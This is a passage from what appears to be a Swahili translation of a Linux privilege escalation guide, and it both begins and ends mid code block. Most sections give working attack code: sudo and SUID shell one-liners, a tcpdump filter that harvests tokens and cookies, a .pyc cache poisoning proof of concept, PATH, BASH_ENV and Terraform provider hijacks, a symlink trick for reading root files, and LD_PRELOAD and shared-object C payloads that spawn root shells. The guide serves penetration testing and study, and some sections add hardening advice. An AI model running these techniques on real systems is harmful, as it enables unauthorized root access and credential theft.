# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS kama kichanganuzi cha mtandao (hali ya mtandao pekee)

Mbali na ukaguzi wa ndani wa PE, linPEAS inaweza kufanya kazi kama kichanganuzi maalumu cha mtandao. Hutumia programu zinazopatikana kwenye `$PATH` (kwa kawaida `fping`, `ping`, `nc`, `ncat`) na haisakinishi zana.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Ukipitisha `-d`, `-p`, au `-i` bila `-t`, linPEAS hufanya kazi kama kichanganuzi safi cha mtandao (huruka ukaguzi mwingine wa upanuzi wa mamlaka).

### <span class="translation-source-anchor" id="sniffing"></span>Kunusa trafiki

Angalia kama unaweza kunasa trafiki. Ukiweza, huenda ukaweza kupata baadhi ya vitambulisho vya kuingia.

```
timeout 1 tcpdump
```

Ukaguzi wa haraka wa vitendo:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Kiolesura cha loopback (`lo`) ni muhimu hasa baada ya kutumia mwanya, kwa sababu huduma nyingi za ndani pekee huonyesha tokeni/kuki/vitambulisho vya kuingia hapo:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Nasa sasa, changanua baadaye:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Watumiaji

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Uhesabuji wa Jumla

Angalia **wewe ni nani** , una **haki** zipi, ni **watumiaji** gani wapo kwenye mifumo, ni wapi wanaoweza **kuingia** na ni wapi walio na **haki za root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>UID Kubwa

Baadhi ya matoleo ya Linux yaliathiriwa na hitilafu inayowaruhusu watumiaji wenye **UID > INT_MAX** kupandisha haki zao. Maelezo zaidi: [hapa](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [hapa](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) na [hapa](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Itumie vibaya** kwa kutumia: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Vikundi

Angalia kama wewe ni **mwanachama wa kikundi fulani** kinachoweza kukupa haki za root:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Ubao wa kunakili

Angalia kama kuna kitu chochote cha kuvutia kwenye ubao wa kunakili (ikiwezekana)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Sera ya Nenosiri

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Manenosiri yanayojulikana

Ikiwa **unajua nenosiri lolote** la mazingira, **jaribu kuingia kama kila mtumiaji** kwa kutumia nenosiri hilo.

### <span class="translation-source-anchor" id="su-brute"></span>Brute force ya su

Ikiwa hujali kusababisha kelele nyingi na programu za `su` na `timeout` zipo kwenye kompyuta, unaweza kujaribu kufanya brute force ya watumiaji kwa kutumia [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) yenye kigezo cha `-a` pia hujaribu kufanya brute force ya watumiaji.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Matumizi mabaya ya PATH inayoweza kuandikwa

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Ukigundua kuwa unaweza **kuandika ndani ya folda fulani ya $PATH** , unaweza kuinua ruhusa kwa **kuunda mlango wa nyuma ndani ya folda inayoweza kuandikwa** wenye jina la amri itakayoendeshwa na mtumiaji mwingine (ikiwezekana root), na ambayo **haipakwi kutoka kwenye folda iliyo kabla** ya folda yako inayoweza kuandikwa katika $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO na SUID

Huenda ukaruhusiwa kutekeleza amri fulani kwa kutumia sudo, au amri hizo zikawa na biti ya suid. Kagua kwa kutumia:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Baadhi ya **amri zisizotarajiwa hukuruhusu kusoma na/au kuandika faili, au hata kutekeleza amri**.<sup>[[8]](#references)</sup> Kwa mfano:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Usanidi wa Sudo unaweza kumruhusu mtumiaji kutekeleza amri fulani kwa ruhusa za mtumiaji mwingine bila kujua nenosiri.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

Katika mfano huu, mtumiaji `demo` anaweza kuendesha `vim` kama `root`; sasa ni rahisi sana kupata shell kwa kuongeza ufunguo wa ssh kwenye folda ya root au kwa kuita `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Ulinganisho wa Bash usionukuliwa katika hati ya sudo

Katika Bash, upande wa kulia wa `[[ "$protected" == $candidate ]]` ni mchoro wa kulinganisha. Ikiwa hati ya sudo yenye uwezo wa root inajaza `candidate` kutoka kwenye faili inayodhibitiwa na mpigaji, thamani kama vile `prefix*` inaweza kulingana na mwanzo wa mfuatano unaolindwa. Njia tofauti za mafanikio na hitilafu zinaweza kufichua taarifa ya kiambishi awali. Weka nukuu kwenye upande wa kulia (`[[ "$protected" == "$candidate" ]]`) wakati lengo ni kulinganisha thamani halisi. Kagua hoja halisi za sudo, chanzo cha ingizo na tabia ya matawi inayoonekana kabla ya kuhitimisha kuwa ulinganisho usionukuliwa unaweza kutumiwa vibaya. [Mwongozo wa GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) unaeleza tabia hii ya mchoro wa kulinganisha.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Faili za mradi wa PrusaSlicer chini ya sudo

Ruhusa ya sudo isiyo na vizuizi na yenye uwezo wa root kwa `prusaslicer` au `prusa-slicer` inapaswa kuchunguzwa ikiwa mtumiaji anaweza kuchagua mradi wa `.3mf` utakaokatwa. Mradi unaweza kuwa na hati ya uchakataji wa baada ya hatua inayoendeshwa G-code inaposafirishwa; miradi iliyoundwa kwa makusudi inaweza kutekeleza amri katika PrusaSlicer hadi toleo la 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Thibitisha sheria halisi ya sudo, toleo la programu na marekebisho ya muuzaji, chanzo cha mradi, na iwapo njia husika ya usafirishaji inaendeshwa kabla ya kuhitimisha kuwa mpaka wa ruhusa unaweza kuvukwa. Hoja ya mradi isiyobadilika au sera inayotumika ya `NOEXEC` inaweza kubadilisha matokeo. Kugundua tu kwamba programu ya kukata imewekwa hakuthibitishi kuwepo kwa njia ya kuongeza ruhusa.

### SETENV

Agizo hili humruhusu mtumiaji **kuweka kigezo cha mazingira** wakati wa kutekeleza kitu:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Mfano huu, **unaotokana na mashine ya HTB Admirer**, ulikuwa **hatarini** kwa **utekaji wa PYTHONPATH** ili kupakia maktaba yoyote ya Python wakati hati inaendeshwa kama root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Kuweka sumu kwenye `__pycache__` / `.pyc` inayoweza kuandikwa katika uingizaji wa Python unaoruhusiwa na sudo

Ikiwa **hati ya Python inayoruhusiwa na sudo** itaingiza moduli ambayo saraka ya kifurushi chake ina **`__pycache__` inayoweza kuandikwa**, huenda ukaweza kubadilisha `.pyc` iliyoakibishwa na kupata utekelezaji wa msimbo kama mtumiaji mwenye mamlaka wakati wa uingizaji unaofuata.<sup>[[30]](#references)</sup>

- Sababu ya kufanya kazi:
  - CPython huhifadhi akiba za bytecode katika `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>.
  - Kitafsiri hukagua **kichwa** (magic + metadata ya muhuri wa muda/hash inayohusishwa na chanzo), kisha hutekeleza kitu cha msimbo kilichoserialishwa kilichohifadhiwa baada ya kichwa hicho.
  - Ikiwa unaweza **kufuta na kuunda upya** faili iliyoakibishwa kwa sababu saraka inaweza kuandikwa, faili ya `.pyc` inayomilikiwa na root lakini isiyoweza kuandikwa bado inaweza kubadilishwa.
- Njia ya kawaida:
  - `sudo -l` inaonyesha hati au kifungashio cha Python unachoweza kuendesha kama root.
  - Hati hiyo huingiza moduli ya ndani kutoka `/opt/app/`, `/usr/local/lib/...`, n.k.
  - Saraka ya `__pycache__` ya moduli iliyoingizwa inaweza kuandikwa na mtumiaji wako au na kila mtu.

Ukaguzi wa haraka:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Ikiwa unaweza kukagua hati yenye mamlaka, tambua moduli zilizoingizwa na njia yao ya akiba:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Mtiririko wa kutumia mwanya:

1. Endesha hati inayoruhusiwa na sudo mara moja ili Python iunde faili halali ya akiba ikiwa bado haipo.
2. Soma baiti 16 za kwanza kutoka kwenye `.pyc` halali na uzitumie tena kwenye faili yenye msimbo hasidi.
3. Kompilisha kitu cha msimbo cha payload, kitumie `marshal.dumps(...)`, futa faili ya awali ya akiba, kisha uliunde upya likiwa na kichwa asilia pamoja na bytecode yako hasidi.
4. Tekeleza tena hati iliyoruhusiwa na sudo ili uingizaji utekeleze mzigo wako kama root.

Vidokezo muhimu:

- Kutumia tena kichwa cha awali ni muhimu kwa sababu Python hukagua metadata ya akiba dhidi ya faili chanzo, si kama mwili wa bytecode unalingana kweli na chanzo.
- Hili ni muhimu hasa faili chanzo linapomilikiwa na root na halina ruhusa ya kuandikwa, lakini saraka ya `__pycache__` inayolizunguka ina ruhusa hiyo.
- `PYTHONDONTWRITEBYTECODE=1` na `python -B` huzuia Python kuandika faili mpya za `.pyc`; **hazizuii** kupakia akiba halali iliyopo ambayo imebadilishwa na mshambuliaji. Kikomo muhimu ni iwapo mtumiaji mwenye mapendeleo ya chini anaweza kubadilisha akiba ambayo uingizaji wenye mapendeleo ya juu utakubali. Python hukagua metadata ya muhuri wa muda/ukubwa au heshi kabla ya kupakia bytecode iliyohifadhiwa kwenye akiba. Tazama [marejeleo ya uingizaji ya Python](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) na [nyaraka za mstari wa amri](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Muundo wa chini kabisa wa uthibitisho wa dhana:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Hakikisha hakuna saraka katika njia ya uingizaji ya Python yenye mapendeleo ya juu inayoweza kuandikwa na watumiaji wenye mapendeleo ya chini, ikijumuisha `__pycache__`.
- Kagua umiliki na ruhusa za saraka za akiba, ikijumuisha faili zilizopo za `.pyc`. Kuzima uandishi wa bytecode kunaweza kupunguza uundaji wa akiba mpya, lakini hakufanyi akiba iliyopo inayoweza kubadilishwa isiwe hatari.
- Chukulia moduli za Python za ndani na saraka za akiba zinazoweza kuandikwa kama unavyochukulia hati za shell au maktaba za pamoja zinazoweza kuandikwa na ambazo hutekelezwa na root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV iliyohifadhiwa kupitia sudo env_keep → shell ya root

Ikiwa sudoers inahifadhi `BASH_ENV` (kwa mfano, `Defaults env_keep+="ENV BASH_ENV"`), unaweza kutumia tabia ya Bash ya kuanzisha shell isiyoingiliana ili kutekeleza msimbo wowote kama root unapotekeleza amri iliyoruhusiwa.<sup>[[24]](#references)</sup>

- Kwa nini inafanya kazi: Kwa shell zisizoingiliana, Bash hutathmini `$BASH_ENV` na kupakia faili hiyo kabla ya kutekeleza hati lengwa. Sheria nyingi za sudo huruhusu kutekeleza hati au kifungashio cha shell. Ikiwa sudo itahifadhi `BASH_ENV`, faili yako itapakiwa kwa mapendeleo ya root.<sup>[[23]](#references)</sup>

- Requirements:
  - Sheria ya sudo unayoweza kutekeleza (lengo lolote linaloita `/bin/bash` bila mwingiliano, au hati yoyote ya bash).
  - `BASH_ENV` ipo kwenye `env_keep` (kagua kwa `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Ondoa `BASH_ENV` (na `ENV`) kwenye `env_keep`; pendelea `env_reset`.
  - Epuka vifungashio vya shell kwa amri zinazoruhusiwa na sudo; tumia programu tekelezi ndogo.
  - Fikiria kuwezesha uandikaji wa kumbukumbu za I/O za sudo na arifa wakati vigezo vya mazingira vilivyohifadhiwa vinapotumika.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform kupitia sudo huku HOME ikihifadhiwa (!env_reset)

Sudo inaporuhusu Terraform kutekelezwa kama mtumiaji mwenye mapendeleo ya juu zaidi, `!env_reset` ni kidokezo cha kukagua ni vigezo vipi vya mazingira vinavyosalia chini ya sheria hiyo mahususi. Thibitisha `HOME` au `TF_CLI_CONFIG_FILE` inayotumika kabla ya kuchukulia `.terraformrc` au `terraform.rc` inayoweza kuandikwa na mpigaji kuwa ndiyo usanidi amilifu wa CLI. Ingizo la `provider_installation.dev_overrides` huwa na umuhimu tu ikiwa amri isiyobadilika ya Terraform inapakia mtoa huduma huyo na mpigaji anaweza kuweka programu yake tekelezi kwenye saraka iliyochaguliwa.<sup>[[25]](#references)</sup>

- Elekeza mtoa huduma anayehitajika kwenye saraka inayoweza kuandikwa, kisha weka programu-jalizi hasidi iliyopewa jina la mtoa huduma (kwa mfano, `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform itashindwa katika makubaliano ya programu-jalizi ya Go, lakini itatekeleza msimbo hasidi kama mtumiaji root kabla haijafungwa, na kuacha ganda la SUID nyuma.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Kubatilisha TF_VAR + kukwepa uthibitishaji wa symlink

Vigezo vya Terraform vinaweza kutolewa kupitia vigezo vya mazingira vya `TF_VAR_<name>` ikiwa kanuni mahususi ya sudo inavihifadhi. **Kusoma** kiungo cha chanzo pia kunahitaji mtoa huduma anayefuata kiungo na kunakili matokeo yaliyolindwa hadi mahali ambapo mwitaji anaweza kuyasoma. **Kuandika** kwenye kiungo cha lengwa kunahitaji kando kipengee cha lengwa kinachodhibitiwa na mwitaji na mtoa huduma mwenye mamlaka anayekifuata wakati wa kuandika; kazi ya baadaye iliyoratibiwa ni mojawapo tu ya matokeo yanayowezekana. Kagua ruhusa halisi ya sudo, faili husika za `.tf`, usanidi uliochaguliwa wa CLI, na umiliki wa njia kwa kutumia amri za kusoma pekee kama vile `sudo -l`, `stat` na `readlink` kabla ya kujaribu mojawapo ya njia hizo. Uthibitishaji hafifu wa kileksika kama vile `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` hauchanganui symlink:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform hufuata symlink na kunakili faili halisi ya `/root/root.txt` hadi mahali ambapo mshambuliaji anaweza kulisoma. Mbinu hiyo hiyo inaweza kutumika **kuandika** kwenye njia zenye ruhusa za juu kwa kuunda mapema symlink za mahali lengwa (kwa mfano, kuelekeza njia ya lengwa ya mtoa huduma ndani ya `/etc/cron.d/`).

### requiretty / !requiretty

Kwenye baadhi ya usambazaji wa zamani, sudo inaweza kusanidiwa kwa `requiretty`, inayolazimisha sudo kufanya kazi tu kutoka kwenye TTY shirikishi. Ikiwa `!requiretty` imewekwa (au chaguo hilo halipo), sudo inaweza kutekelezwa kutoka kwenye miktadha isiyo shirikishi kama vile makombora ya nyuma, kazi za cron au hati za programu.

```bash
Defaults !requiretty
```

Hili si udhaifu wa moja kwa moja lenyewe, lakini linapanua hali ambazo kanuni za sudo zinaweza kutumiwa vibaya bila kuhitaji PTY kamili.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / secure_path isiyo salama → utekaji wa PATH

Ikiwa `sudo -l` itaonyesha `env_keep+=PATH` au `secure_path` iliyo na vipengee vinavyoweza kuandikwa na mshambuliaji (kwa mfano, `/home/<user>/bin`), amri ya nje isiyo na njia kamili ndani ya lengo linaloruhusiwa na sudo inaweza kufunikwa.<sup>[[3]](#references)</sup> Kutokuwepo kwa `secure_path` inayotumika pia kunastahili kuchunguzwa **ikiwa** mazingira ya sudo ya amri yanahifadhi `PATH` inayodhibitiwa na mwitaji; kutokuwepo kwake pekee hakuthibitishi kuwa ndivyo ilivyo. Soma hati ya programu iliyoruhusiwa bila kuiendesha, kisha thibitisha RunAs na kanuni ya hoja zilizo halisi, njia ya utafutaji wa amri inayotumika, na saraka ya awali inayoweza kuandikwa na kupitiwa na iliyo na jina la amri. Uthibitishaji, `NOEXEC`, amri zilizojengewa ndani ya ganda, na njia kamili za amri vinaweza kubadilisha matokeo.

- Mahitaji: kanuni ya sudo (mara nyingi `NOPASSWD`) inayoendesha hati ya programu/jozi inayopiga amri bila njia kamili (`free`, `df`, `ps`, n.k.) na ingizo la PATH linaloweza kuandikwa na kutafutwa kwanza.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Utekelezaji wa Sudo unaokwepa njia
**Rukia** ili kusoma faili nyingine au kutumia **symlink**. Kwa mfano, kwenye faili ya sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Ikiwa **kibambo-mbadala** kinatumika (\*), ni rahisi zaidi:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Hatua za kukabiliana**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Amri ya Sudo/jozi ya SUID isiyo na njia ya amri

Ikiwa **ruhusa ya sudo** imetolewa kwa amri moja **bila kubainisha njia**: _hacker10 ALL= (root) less_ unaweza kuitumia vibaya kwa kubadilisha kigezo cha PATH

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Mbinu hii pia inaweza kutumiwa ikiwa faili jozi ya **suid** **inatekeleza amri nyingine bila kubainisha njia yake (kagua kila mara kwa kutumia** _**strings**_ **maudhui ya faili jozi ya SUID isiyo ya kawaida)**.

[Mifano ya payload za kutekeleza.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Faili jozi ya SUID yenye njia ya amri

Ikiwa faili jozi ya **suid** **inatekeleza amri nyingine kwa kubainisha njia**, basi unaweza kujaribu **kuhamisha (export) kitendakazi** chenye jina linalolingana na amri inayoitwa na faili ya suid.

Kwa mfano, ikiwa faili jozi ya suid inaita _**/usr/sbin/service apache2 start**_ , unapaswa kujaribu kuunda kitendakazi na kukihamisha (export):

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Kisha, unapoita faili jozi ya suid, kitendakazi hiki kitatekelezwa

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Vifuniko maalum vya kunakili vya SUID

Huduma ya SUID inayomilikiwa na root na inayokubali njia za chanzo na lengwa inaweza kuvuka mipaka miwili tofauti ya uaminifu. Ikiwa itaunda amri ya shell kutoka kwa mojawapo ya hoja hizo (kwa mfano, kupitisha amri ya `cp` iliyoundwa kwa `system()`), metaalama za shell zinaweza kutekeleza amri nyingine kwa kutumia mapendeleo yake yanayotumika. Hata ikiita `cp` kwa usalama bila kutumia shell, njia ya lengwa isiyozuiliwa inaweza kuruhusu uandishi wowote wa faili wenye mapendeleo, kama vile `/etc/passwd`. Kagua jinsi kifuniko kinavyoshughulikia hoja, tabia ya UID inayotumika, vizuizi vya lengwa, na iwapo faili iliyonakiliwa hubakiza maudhui yanayodhibitiwa na mpigaji; hitilafu ya kawaida ya `cp` au biti ya SUID peke yake si uthibitisho wa njia yoyote kati ya hizo. Hesabu faili jozi na ruhusa zake bila kufanya mabadiliko kabla ya majaribio yoyote ya mikono.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Hati inayoweza kuandikwa na kutekelezwa na kifuniko cha SUID

Usanidi usio sahihi unaotokea mara nyingi katika programu maalum ni kifuniko cha faili jozi ya SUID kinachomilikiwa na root na kinachotekeleza hati, huku hati yenyewe ikiweza kuandikwa na watumiaji wenye mapendeleo ya chini.

Muundo wa kawaida:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Ikiwa `/usr/local/bin/backup.sh` inaweza kuandikwa, unaweza kuongeza amri za payload kisha utekeleze kifuniko cha SUID:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Ukaguzi wa haraka:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Njia hii ya kushambulia hutokea hasa mara nyingi katika vifuniko vya "matengenezo"/"nakala rudufu" vinavyosambazwa ndani ya `/usr/local/bin`.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD na **LD_LIBRARY_PATH**

Kigezo cha mazingira cha **LD_PRELOAD** hutumika kubainisha maktaba moja au zaidi za pamoja (faili za .so) zitakazopakiwa na kipakiaji kabla ya maktaba nyingine zote, ikiwemo maktaba ya kawaida ya C (`libc.so`). Mchakato huu unajulikana kama kupakia maktaba mapema.

Hata hivyo, ili kudumisha usalama wa mfumo na kuzuia unyonyaji wa kipengele hiki, hasa katika vitekelezi vya **suid/sgid** , mfumo hutekeleza masharti fulani:

- Kipakiaji hupuuza **LD_PRELOAD** kwa vitekelezi ambavyo kitambulisho halisi cha mtumiaji (_ruid_) hakilingani na kitambulisho cha mtumiaji kinachotumika (_euid_).
- Kwa vitekelezi vya suid/sgid, hupakiwa mapema maktaba zilizo katika njia za kawaida pekee, na ambazo pia zina suid/sgid.

Upanuzi wa haki unaweza kutokea ikiwa una uwezo wa kutekeleza amri kwa kutumia `sudo` na matokeo ya `sudo -l` yanajumuisha kauli **env_keep+=LD_PRELOAD**. Mipangilio hii huruhusu kigezo cha mazingira cha **LD_PRELOAD** kuendelea kuwepo na kutambuliwa hata amri zinapoendeshwa kwa kutumia `sudo`, jambo linaloweza kusababisha utekelezaji wa msimbo wowote kwa kutumia haki zilizoinuliwa.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Hifadhi kama **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Kisha **ikusanye** kwa kutumia:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Hatimaye, **inua haki** kwa kuiendesha

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Upanuzi wa haki unaofanana unaweza kutumiwa vibaya ikiwa mshambuliaji anadhibiti kigezo cha mazingira cha **LD_LIBRARY_PATH** , kwa kuwa anadhibiti njia ambayo maktaba zitatafutwa.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Programu ya SUID – kuingiza .so

Unapokutana na programu iliyo na ruhusa za **SUID** ambayo inaonekana isiyo ya kawaida, ni vyema kuthibitisha ikiwa inapakia faili za **.so** ipasavyo. Hili linaweza kukaguliwa kwa kutekeleza amri ifuatayo:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Kwa mfano, kukutana na hitilafu kama _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ kunaashiria uwezekano wa kuitumia vibaya.

Ili kuitumia vibaya, tengeneza faili ya C, kwa mfano _"/path/to/.config/libcalc.c"_, yenye msimbo ufuatao:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Msimbo huu, ukishakusanywa na kutekelezwa, unalenga kuinua haki kwa kubadilisha ruhusa za faili na kutekeleza ganda lenye haki zilizoinuliwa.

Kusanya faili ya C iliyo hapo juu kuwa faili ya kitu kinachoshirikiwa (.so) kwa kutumia:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Hatimaye, kuendesha programu ya SUID iliyoathiriwa kunapaswa kuanzisha unyonyaji huo, na hivyo kuruhusu uwezekano wa kuhatarisha mfumo.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Utekaji nyara wa kitu kinachoshirikiwa

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Sasa kwa kuwa tumepata programu ya SUID inayopakia maktaba kutoka kwenye folda tunayoandika, hebu tuunde maktaba kwenye folda hiyo kwa jina linalohitajika:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
